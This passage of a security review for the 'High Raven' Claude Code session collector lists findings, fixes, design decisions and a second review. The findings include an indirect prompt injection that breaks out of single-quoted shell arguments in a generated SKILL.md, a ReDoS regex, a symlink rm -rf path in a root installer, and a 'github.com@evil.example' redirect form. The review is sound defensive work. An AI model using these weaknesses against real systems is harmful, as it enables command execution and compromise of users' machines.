- **Root cause:** The generated `SKILL.md` instructs Claude Code to execute `%COMMAND% summary%ACCOUNT% --text 'TEXT'` (and `link --pr 'URL'`) in the shell, relying solely on a prompt instruction ("no quotes, apostrophes or backticks") to keep LLM-generated text inside single quotes.
- **Impact:** Under indirect prompt injection—especially when a user auto-allows `Bash(highraven-collector:*)`—a single quote in `TEXT` breaks out of single-quoted shell arguments and runs arbitrary commands.
- **Remediation:** Add stdin support to `highraven-collector summary` (`--text -` or implicit stdin) and update `SKILL.md` to use a single-quoted heredoc (`<<'HIGHRAVEN_EOF'`), documenting against wildcard Bash allowlists.

### M-10 — Polynomial ReDoS on the watcher main thread in `promptTitle()`

- **Locations:** [Text.cpp](../src/watcher/Text.cpp) (lines 63–81), [ClaudeAdapter.cpp](../src/watcher/ClaudeAdapter.cpp) (lines 154–159)
- **Root cause:** `promptTitle()` runs regex `<(system-reminder|local-command-(?:caveat|stdout|stderr))\b[^<>]*>.*?</\1\s*>` (`DotMatchesEverythingOption`) over the untruncated prompt (up to 16 MB). With backreference `\1`, repeated unclosed opening tags trigger quadratic scanning synchronously on the watcher's main event loop.
- **Impact:** A large prompt or forged hook event with many unclosed `<system-reminder>` tags freezes the watcher's main thread.
- **Remediation:** Replace the backreference regex with a linear-time single-pass tag stripper (and cap the scanned input size if appropriate).

### M-11 — Ghost session poisoning causes permanent HTTP 500 on `POST /events`

- **Locations:** [Board.cpp](../src/collector/Board.cpp) (lines 185–212), [Store.cpp](../src/collector/Store.cpp) (lines 139–174)
- **Root cause:** In `Board::apply()`, when `m_members.find(id) == m_members.end()`, `m_store.addSession(id, true)` (`INSERT INTO sessions ...`, no `ON CONFLICT`) runs before `m_store.addEvent(event)`. If `event.id` already exists in `events`, `addEvent()` hits `ON CONFLICT(id) DO NOTHING`, returns `false`, and skips inserting `id` into `added`. `transaction.commit()` still commits the empty `sessions` row while `m_members` never records `id`.
- **Impact:** Any watcher sending one event reusing an existing `event.id` with a new `sessionKey` poisons SQLite's `sessions` table; every subsequent `POST /events` batch containing any event for that `sessionKey` fails with `UNIQUE constraint failed: sessions.id` (HTTP 500) permanently until Collector restarts.
- **Remediation:** Only insert the `sessions` row when `addEvent()` actually inserts a new event (or use `INSERT OR IGNORE` and avoid creating orphan `sessions` rows for duplicate events).

### M-12 — Unbounded event timestamps (CPU/memory DoS, pruning bypass, permanent pinning, and sort breakage)

- **Locations:** [Board.cpp](../src/collector/Board.cpp) (lines 189, 575–582), [Event.cpp](../src/protocol/Event.cpp) (lines 270–272), [Time.cpp](../src/protocol/Time.cpp) (lines 53–114)
- **Root cause:** `Board::apply()` checks only `event.time < m_logStart` (which stays `1970-01-01T00:00:00Z` until the first prune, or forever if `keep_events: "0"`) and performs no upper-bound check on `event.time`.
- **Impact:**
  - **Backdated (`1970`):** `Board::history()` loops day-by-day from today back to 1970 (~20,800 iterations on the single-threaded event loop) per request.
  - **Far-future (`9999`):** Bypasses pruning and stale/archival clocks permanently, pins to the top of `GET /sessions`, forces indefinite `ForgePoller` polling and full SQLite `rebuilt()` scans, and adding `stuck` duration can emit a 5-digit year (`10000-...`) breaking SQLite's fixed-width lexicographical time comparisons.
- **Remediation:** Reject events with `event.time > now() + 10min` and `event.time < now() - keepEvents` (or year < 2020 when `keepEvents == 0`), and cap the day-iteration span in `Board::history()`.

### M-13 — Unbounded collector storage, memory, SSE connections, and forge worker threads

- **Locations:** [Board.cpp](../src/collector/Board.cpp) (lines 180–238), [SessionTimeline.cpp](../src/collector/SessionTimeline.cpp) (lines 126–127), [LiveStream.cpp](../src/collector/LiveStream.cpp) (lines 66–89), [QtHttpServer.cpp](../src/collector/QtHttpServer.cpp) (lines 344–357), [ForgeConfig.cpp](../src/forge/ForgeConfig.cpp) (lines 199–229), [ForgePoller.cpp](../src/collector/ForgePoller.cpp) (lines 250–271)
- **Root cause:**
  1. `sessions`, `told_waits`, and `Board::m_members` are never pruned; `SessionTimeline::act()` merges `event.agentData` keys into `m_session.agentData` with no cumulative size cap (persisted into `sessions.base`).
  2. `QtHttpServer::hasRoomFor()` only limits strangers; an authenticated machine can open unlimited concurrent `GET /stream` SSE connections.
  3. `ForgeConfig` imposes no entry cap, and `ForgePoller::poll()` spawns one OS `QThread` per forge entry simultaneously every 15s.
- **Impact:** A compromised or malfunctioning paired machine can exhaust collector RAM, disk, file descriptors, or OS threads.
- **Remediation:** Cap cumulative `m_session.agentData` serialized size (e.g., 4 KB), total/per-machine SSE connections in `LiveStream`, forge config entries (e.g., <= 50), and concurrent worker threads in `ForgeCalls`; prune old archived sessions and `told_waits`.

### M-14 — Forge token scope escalation (`owners` modification), `ntfy` token permission check gap, and `ClaimDesk` suppression

- **Locations:** [ForgeSettings.cpp](../src/collector/ForgeSettings.cpp) (lines 62–80), [CollectorConfig.cpp](../src/collector/CollectorConfig.cpp) (lines 99–106), [ClaimDesk.cpp](../src/collector/ClaimDesk.cpp) (lines 29–32), [Api.cpp](../src/collector/Api.cpp) (line 396)
- **Root cause:**
  1. `ForgeSettings::change()` forbids changing `host`, `kind`, or `api` without re-supplying `token`, but allows widening or removing `owners` while reusing `before.token`—letting a remote UI machine redirect a multi-org PAT to poll private orgs it was restricted away from.
  2. `CollectorConfig::load()` computes `hasTokens = !config.forges.entries().isEmpty()`, ignoring `ntfy.token` (including a stored `ntfy.token` with empty `address`), so an exposed `config.json` holding an `ntfy` token neither fails startup if `makePrivate()` fails nor logs a rotation warning.
  3. `ClaimDesk::claim()` lets any watcher overwrite an active or settled round with `{"shown": true}`, silently suppressing notifications on all other machines; and `Api::noticeRoute()` calls `m_board.noticesAfter(id - 1)` (O(N) scan + JSON decode) per claim.
- **Remediation:** Require re-supplying `token` whenever `owners` is widened or removed (or restrict edits to `access.openPairing`); include `ntfy` tokens in `hasTokens` in `CollectorConfig::load()`; add an O(1) `Store::notice(id, since)` lookup and prevent `shown: true` from overriding an already-settled winner.

### M-15 — UDP discovery candidate poisoning in `CollectorPairer`

- **Locations:** [CollectorPairer.cpp](../src/paired/CollectorPairer.cpp) (lines 52–79), [ConnectDialog.cpp](../src/dialogs/ConnectDialog.cpp) (lines 159–161)
- **Root cause:** `CollectorPairer` deduplicates UDP discovery responses strictly by `fingerprint`, retaining the first response's `name` and `isOpenForPairing` while discarding those fields on subsequent answers with the same fingerprint. Because fingerprints are broadcast in plaintext UDP, any LAN host knows the real collector's fingerprint.
- **Impact:** A LAN attacker can race the real collector with a spoofed reply using the real fingerprint and `isOpenForPairing: false`, while advertising a rogue collector with the real name and `isOpenForPairing: true`—sorting the rogue collector to row 0 (auto-selected in `ConnectDialog`) and hiding the real collector as `"not open"`. (The SAS number comparison still defends against MITM if the user verifies the digits.)
- **Remediation:** Merge `known->isOpen = known->isOpen || one.answer.isOpenForPairing` rather than first-wins, and avoid letting an unauthenticated UDP reply suppress another candidate's open status.

### M-16 — macOS `preinstall` (running as `root`) performs unchecked `rm -rf` inside admin-writable `/Applications`

- **Locations:** [preinstall](../packaging/macos/installer/main/preinstall) (lines 7–8, 40–45), [common.sh](../packaging/macos/installer/common.sh) (lines 7–18)
- **Root cause:** Running as `root`, `preinstall` checks `[ -d "/Applications/High Raven/High Raven Collector.app" ]` and runs `rm -rf` on three paths inside `/Applications/High Raven`, which resides in `root:admin` `0775` `/Applications`. An `admin`-group user can place a symlink at `/Applications/High Raven` so `root` traverses it and deletes matching `.app` paths in an arbitrary directory. Lines 7–8 also run `: > "$TO_START"` without symlink checks, and `common.sh` does not set a clean `PATH`.
- **Remediation:** Verify `[ ! -L "/Applications/High Raven" ]` and `root:wheel` ownership before legacy cleanup; create `/Library/Application Support/High Raven` with `install -d -m 700 -o root -g wheel` and unlink `$TO_START` before recreating; set `PATH=/usr/bin:/bin:/usr/sbin:/sbin` in `common.sh`.

### M-17 — Supply chain: unpinned `aqtinstall` PyPI download and mutable action/workflow tags in release CI

- **Locations:** [setup.ps1](../scripts/setup.ps1) (line 35), [setup.sh](../scripts/setup.sh) (line 53), [release.yml](../.github/workflows/release.yml) (lines 25–76, 179), [Dockerfile](../tools/linux/Dockerfile) (line 21)
- **Root cause:** Release build jobs (`macos-build`, whose artifacts `macos-sign` then signs and notarizes, and `windows`) run `uvx --from aqtinstall` with no version pin and no hash verification, reference mutable action/workflow tags (`@v7`, `@v10.4.0`, `@v6`, `@v0.15.0`) and unpinned `brew install ninja`, and restore `.qt` from `actions/cache@v6`.
- **Impact:** A compromised PyPI release of `aqtinstall` or a transitive dependency, a poisoned GitHub Actions cache, or a hijacked action tag can compromise binaries prior to Developer ID signing and release publishing.
- **Remediation:** Lock `aqtinstall` and its transitive dependencies with SHA-256 hashes (e.g., `uv` lockfile / `--require-hashes`), pin all actions and reusable workflows in `release.yml` to 40-character commit SHAs, and avoid restoring shared caches in release build jobs.

### M-18 — PID / process group reuse race (`SIGKILL` after child reap) and non-transactional forge writes

- **Locations:** [ProcessTree_posix.cpp](../src/platform/core/ProcessTree_posix.cpp) (lines 25–45), [ChildProcess.cpp](../src/platform/core/ChildProcess.cpp) (lines 52–145), [ForgePoller.cpp](../src/collector/ForgePoller.cpp) (lines 459–478), [ForgeStore.cpp](../src/collector/ForgeStore.cpp) (lines 113–122)
- **Root cause:**
  1. `ProcessTree::~ProcessTree()` unconditionally sends `::kill(-d->group, SIGKILL)` after `QProcess` has already reaped the child (and in `ChildProcess::finish()`, after an additional `Qt::QueuedConnection` delay), risking killing an unrelated user process group if the PID/PGID was recycled.
  2. `ForgePoller::keep()` calls `m_board.addNotice()` (updating in-memory state and firing `ntfy` webhooks) inside an uncommitted `Store::Transaction`, and `ForgeStore::prune()` runs 6 `DELETE` statements outside any transaction.
- **Remediation:** Skip `::kill(-d->group, SIGKILL)` after normal child exit/reap (or prevent PGID reuse before signaling); emit notices in `ForgePoller::keep()` only after `transaction.commit()` succeeds, and wrap `ForgeStore::prune()` in a `Store::Transaction`.

## Low and informational findings

| ID | Severity | Location | Summary and remediation |
|---|---|---|---|
| L-01 | Low-Med | [UiChannel.cpp](../src/platform/channel/UiChannel.cpp) (lines 64–66), [Foreground_windows.cpp](../src/platform/channel/Foreground_windows.cpp) (lines 8–12) | `uichannel::send()` passes untrusted JSON `"pid"` to `allowForeground()`. A value of `0xFFFFFFFF` (`4294967295`) passes `processId > 0` and truncates to `DWORD(ASFW_ANY)`, granting foreground focus to all processes. **Fix:** Query server PID from the pipe handle via `GetNamedPipeServerProcessId()` and reject `>= UINT32_MAX`. |
| L-02 | Low | [ProgramChannel.cpp](../src/platform/channel/ProgramChannel.cpp) (lines 37–76), [UiChannel.cpp](../src/platform/channel/UiChannel.cpp) (lines 104–132) | `askProgram()` reads an unbounded response line (`socket.readLine()` with no byte check), and neither IPC server caps concurrent connections or sets `setReadBufferSize()`. **Fix:** Enforce `kLongestLine` in `askProgram()` and cap active sockets and read buffer sizes on servers. |
| L-03 | Low | `MessageView.cpp` (now in [mirante-dashboard](https://github.com/rrgmc/mirante-dashboard)) (lines 53–60), [CategoriesDialog.cpp](../src/dialogs/CategoriesDialog.cpp) (lines 146–154), [DashboardsDialog.cpp](../src/ui/dashboard/DashboardsDialog.cpp) (lines 29–37), `LayoutEditor.cpp` (now in [mirante-dashboard](https://github.com/rrgmc/mirante-dashboard)) (lines 110–116), [DashboardFiles.cpp](../src/ui/dashboard/DashboardFiles.cpp) (lines 82–96) | `MessageView` heading `QLabel` and several `QMessageBox` dialogs displaying collector, category, dashboard, or tab names omit `setTextFormat(Qt::PlainText)`. **Fix:** Explicitly call `setTextFormat(Qt::PlainText)`. |
| L-04 | Low | [ForgeTokenDialog.cpp](../src/dialogs/ForgeTokenDialog.cpp) (lines 169–203), [ForgeTokensDialog.cpp](../src/dialogs/ForgeTokensDialog.cpp) (line 225) | `createOne()` builds `https://<host><path>` without checking `userInfo().isEmpty()` or path/fragment injection (allowing `github.com@evil.example` phishing redirects); `token.id` is appended to `/forges/tokens/` without `toPercentEncoding()`. **Fix:** Validate `host` with `HostPort::parse()` and percent-encode `token.id`. |
| L-05 | Low | [EventStreamParser.cpp](../src/protocol/EventStreamParser.cpp) (lines 8–53) | `kMaxSize` is checked only after processing an entire chunk and omits `event`/`id` field sizes. **Fix:** Enforce cumulative `m_rest + data + event + id <= kMaxSize` incrementally before appending or dispatching. |
| L-06 | Low | [DiscoveryResponder.cpp](../src/discovery/DiscoveryResponder.cpp) (lines 18–26), [CollectorSeeker.cpp](../src/discovery/CollectorSeeker.cpp) (lines 72–92), [CollectorLink.cpp](../src/paired/CollectorLink.cpp) (lines 114–128) | `AnswerLimiter` keys on `(ip, port)` with a global cap of 32/s (one LAN host can starve others); `CollectorSeeker` has no per-IP cap or local-network sender check; `CollectorLink`/`CollectorPairer` fan out up to 64 concurrent TLS probes. **Fix:** Add per-IP quotas, verify `isOfALocalNetwork(sender)`, and cap concurrent probes. |
| L-07 | Low | [ForgeHttp.cpp](../src/forge/ForgeHttp.cpp) (line 20), [ForgePoller.cpp](../src/collector/ForgePoller.cpp) (lines 183–191), [ForgeConfig.cpp](../src/forge/ForgeConfig.cpp) (lines 72–93) | `SameOriginRedirectPolicy` forwards forge tokens across same-origin redirects; `warnOfPlainHttp()` checks case-sensitive `"http:"` (`"HTTP://"` bypasses warning); `ownersOf()` permits `\n`/`\r`, enabling `ForgeEntry::id()` collisions and log injection. **Fix:** Use `ManualRedirectPolicy`, normalize scheme, restrict `owners` characters, and hash unambiguous JSON for `id()`. |
| L-08 | Low | [Ntfy.cpp](../src/collector/Ntfy.cpp) (lines 59, 81–126) | `Ntfy::next()` has no response byte cap (OOM if server streams an unbounded body); `ntfy.token` is not checked for `isString()` or CR/LF/control chars; `noticeTitle()` sends raw first-prompt titles (`TitleSource::Prompt`, up to 80 chars) to external/plain-HTTP `ntfy`. **Fix:** Abort responses > 64 KB, validate printable ASCII token, and consider omitting prompt-derived titles in `ntfy`. |
| L-09 | Low | [CollectorConfig.cpp](../src/collector/CollectorConfig.cpp) (lines 60–98) | Unknown top-level keys (e.g., a typo in `"listen"`) are silently ignored, failing open to `QHostAddress::Any`; non-object `"rules"` silently resets to defaults. **Fix:** Allowlist top-level keys and require `rules.isObject()`. |
| L-10 | Low | [WatcherStart.cpp](../src/watcher/WatcherStart.cpp) (lines 45–58), [Projects.cpp](../src/watcher/Projects.cpp) (lines 128–149), [HandOver.cpp](../src/hook/HandOver.cpp) (lines 28–32) | `reporterToStart()` omits `isAbsolute()`; `askForRemote()` uses unfiltered `PATH` for `git` and does not strip `GIT_CONFIG_*`/`GIT_EXEC_PATH`; `HookEndpoint::read()` skips hex/quote validation on `token` before raw HTTP header concatenation. **Fix:** Require absolute expected binary paths, filter `PATH` and strip all `GIT_*` vars, and strictly validate 64-char lowercase hex tokens. |
| L-11 | Low | [Text.cpp](../src/watcher/Text.cpp) (lines 63–81), [ClaudeAdapter.cpp](../src/watcher/ClaudeAdapter.cpp) (lines 156–159) | `promptTitle()` does not apply `withoutLocalPaths()`, leaking absolute local paths and OS usernames in `event.title` to collectors and dashboards. **Fix:** Apply `withoutLocalPaths()` in `promptTitle()`. |
| L-12 | Low | [RunKeyAutostart.cpp](../src/platform/core/RunKeyAutostart.cpp) (lines 16–22), [UserRegistry_windows.cpp](../src/platform/core/UserRegistry_windows.cpp) (lines 30–37) | `RunKeyAutostart::command()` appends `m_entry.arguments` unquoted; `SystemRegistry::text()` performs a 1-byte over-read if a `REG_SZ` registry value has 0 bytes. **Fix:** Quote all arguments with `appendQuoted`; verify `data.size() >= sizeof(wchar_t)` and pass an explicit length to `fromWCharArray()`. |
| L-13 | Low | [ToastSetup.cpp](../src/platform/notify/ToastSetup.cpp) (lines 26–33), [Notifier_mac.mm](../src/platform/notify/Notifier_mac.mm) (lines 58–75), [LiveStream.cpp](../src/collector/LiveStream.cpp) (lines 78–131) | Windows `toast::xml()` omits stripping XML 1.0 illegal control characters (causing toast drop); `Notifier_mac.mm` captures raw `[this]` without shutdown synchronization; `LiveStream::remove()` does not disconnect `HttpStream` signals before erasing `shared_ptr<Client>`. **Fix:** Strip XML 1.0 control characters; use shared synchronized state in `Notifier_mac.mm`; disconnect stream and capture `weak_ptr` in `LiveStream`. |
| L-14 | Low | [HighRavenTargets.cmake](../cmake/HighRavenTargets.cmake) (lines 9–26) | Missing explicit compiler/linker hardening flags: MSVC `/guard:cf`, `/CETCOMPAT`, `/HIGHENTROPYVA`, `/SDL`; Linux GCC/Clang `-fstack-protector-strong`, `-D_FORTIFY_SOURCE=2/3`, `-fPIE`/`-pie`, `-Wl,-z,relro,-z,now`, `-fstack-clash-protection`. **Fix:** Add platform hardening flags in `highraven_compile_options()`. |
| L-15 | Info | [OpenLinks.cpp](../src/protocol/OpenLinks.cpp) (lines 18–24), [DashboardFiles.cpp](../src/ui/dashboard/DashboardFiles.cpp) (lines 61–65), `LayoutTreeJson.cpp` (now in [mirante-dashboard](https://github.com/rrgmc/mirante-dashboard)) (lines 84–133), [Spool.cpp](../src/watcher/Spool.cpp) (lines 56–62), [RsaKey_windows.cpp](../src/secure/RsaKey_windows.cpp) (lines 54–81) | Defense-in-depth items: (a) allowlist or display target host for `OpenLinks::web`; (b) cap layout recursion depth/panel count and read bounded bytes in `DashboardFiles`/`Spool`; (c) add `--` separator in `ToastSetup.cpp:23` URI registration; (d) explicitly zero private key and proof buffers (`SecureZeroMemory` / `OPENSSL_cleanse`); (e) consider requiring `access.openPairing` for `DELETE /machines/<id>` on other machines (especially `isLocal`). |

## Design decisions

The review left these open. They were decided on 2026-12-22:

1. **Forge tokens (`H-05`, `M-14`):** every paired computer may still add and change them, addresses in the local network included. From another computer than the collector's own, an address may not lead to the collector itself or to a link-local address, such as a cloud's metadata.
2. **Sessions of another computer (`H-06`):** only the computer that a session belongs to can change it. When that computer is no longer paired, another one can go on with the session.
3. **From the hook to the watcher (`M-04`, `M-05`):** it stays `127.0.0.1`, with a new token at each start and tighter limits. A pipe or a socket would not make the hook faster, and it has 200 ms.
4. **Taking a computer's access away (`L-15`):** every paired computer may still do that, except to the collector's own.

## Prioritized remediation roadmap

1. **Immediate (before first public release):**
   - `H-03`, `M-02`: Block UNC/device/FIFO paths and bound reads in `GitRepository.cpp` and `Transcript.cpp`.
   - `M-01`, `L-03`: Escape all dynamic `QToolTip` strings and enforce `Qt::PlainText` on `MessageView` heading and `QMessageBox` dialogs.
   - `H-04`, `M-16`: Defer `sudo` in macOS `uninstall.command` until after `/Applications` binaries run; add symlink/ownership checks and fixed `PATH` in macOS `preinstall`.
   - `H-05`, `H-06`: Apply forge SSRF/API restrictions and `POST /events` machine/session ownership enforcement.
   - `H-01`, `H-02`: Move Unix IPC sockets into `0700` folders, randomize Windows pipe names in private files, add peer UID/SID verification, and fix Windows `isPrivate()`.
   - `M-17`: Pin `aqtinstall` hashes and commit-SHA-pin all GitHub Actions in `release.yml`.
2. **Near-term (reliability, DoS, and defense-in-depth):**
   - `M-03`, `M-04`, `M-05`: Fix `QtHttpServer` idle stranger keep-alive and `incomingConnection` socket tracking; rotate `HookListener` token per startup and harden `HookListener` limits/parser.
   - `M-06`, `M-07`, `M-18`: Harden `XdgAutostart`, convert file-privacy helpers to fd/handle-based `O_NOFOLLOW` + atomic creation, fix `ProcessTree_posix` post-reap `SIGKILL`, and fix `ForgePoller`/`ForgeStore` transaction atomicity.
   - `M-10`, `M-11`, `M-12`, `M-13`, `M-14`, `M-15`: Fix `promptTitle()` ReDoS, `Board::apply()` ghost-session 500, timestamp bounds, collector resource caps, `owners` widening, `ntfy` token privacy check, `ClaimDesk` O(1) lookup, and `CollectorPairer` discovery merge.
3. **Hardening and polish:**
   - `M-08`, `M-09`: Stdin heredoc for `/highraven-summary`, `CLAUDE_CONFIG_DIR` allowlisting, and prompt-injection delimiters/secret scrubbing for automatic summaries.
   - `L-01`–`L-15`: Compiler hardening flags, `ASFW_ANY` fix, `ForgeTokenDialog` validation, `EventStreamParser` incremental cap, `Ntfy` response cap, `CollectorConfig` strict key allowlist, and key/proof memory zeroization.

## The second review

Status: review of commit `52c9c312`, on 2026-12-28. All 16 findings are fixed, in the change that added this section.

**Scope:** what was added since the first review. That is the apps for Android and iOS (`mobile/`), the pages of sessions (`src/web/`), `src/notices/`, `src/qrcode/`, and the new parts of the collector, the watcher, the UI and the release. The code was read, and the findings N-02, N-03 and N-05 were also seen with small programs on macOS. Nothing was run on Windows or on a phone.

There was no critical or high finding, 2 were medium and 14 low. None let somebody on the network read the board or get a token. The pinned certificates, the pairing, how tokens are kept, the rights of each kind of token, the move to a new primary, the update check and the website's workflow had none.

| ID | Severity | What was found | What was done |
|---|---|---|---|
| N-01 | Medium | To find a pushed tag, the watcher looked at the folder that a command names, also on another server. Windows signs in to that server. | A folder on another server than the session's own counts as not known. |
| N-02 | Medium | Qt opens the files that an SVG names. An icon in a cloned project could make Windows sign in to a server. | An SVG is read without what it names outside of itself (`ImageFile`). A compressed one (`.svgz`) is no longer read. |
| N-03 | Low | The toolbar of a page showed a host's name in Unicode, so it could look like another one. | The name shows in its encoded form. |
| N-04 | Low | A long title or name pushed the host of a sign-in window out of sight. | The host comes first in the title, and has a line of its own that keeps its end. |
| N-05 | Low | A file downloaded from a page had no mark of the internet, so the system did not check it. | It gets one on macOS and Windows. |
| N-06 | Low | `withoutSecrets()` missed passwords with spaces or signs in quotes, and those in a URL without a user. | Both are hidden. |
| N-07 | Low | On Android, a malformed address in a pairing link was looked up in the DNS on the main thread, which ends the app. | The form is checked first. |
| N-08 | Low | On Android, a paired collector that turned hostile could give a notice an ID that made the app crash at each start. | Only a number is taken, from the stream and from the file. |
| N-09 | Low | On both phones, the addresses in a pairing link of a known collector could push out the ones that work. | Only the address that answered goes first. The others come after the known ones. |
| N-10 | Low | On iOS, a pairing that had begun could start again by itself, which cost the collector one of its few tries. | It is tried again only when nothing was sent. |
| N-11 | Low | A phone's token could fetch the tokens for GitHub and GitLab, which no app used. | It cannot any more, and the stream's `forge_access` is gone. |
| N-12 | Low | A phone that was removed went on showing its last copy of the board. | It deletes the copy, and what it shows, when the collector tells it. |
| N-13 | Low | A request with marks had no limit on entries, nor a session on unknown switches. | 500 entries, and 32 rows for a session. |
| N-14 | Low | A machine could send usage readings of any number of accounts. | The 50 read last are kept for each machine. |
| N-15 | Low | A session kept every ended subagent. | The newest 100 are kept. |
| N-16 | Low | The Android build did not check what it downloaded. | The hashes of Gradle, the plugins and the libraries [are in the repository](building.md#the-android-app). What Robolectric downloads for the tests is not covered. |

**For a phone that was lost before this:** its token could fetch the tokens for GitHub and GitLab from a primary, so revoke those there if it may be in other hands.
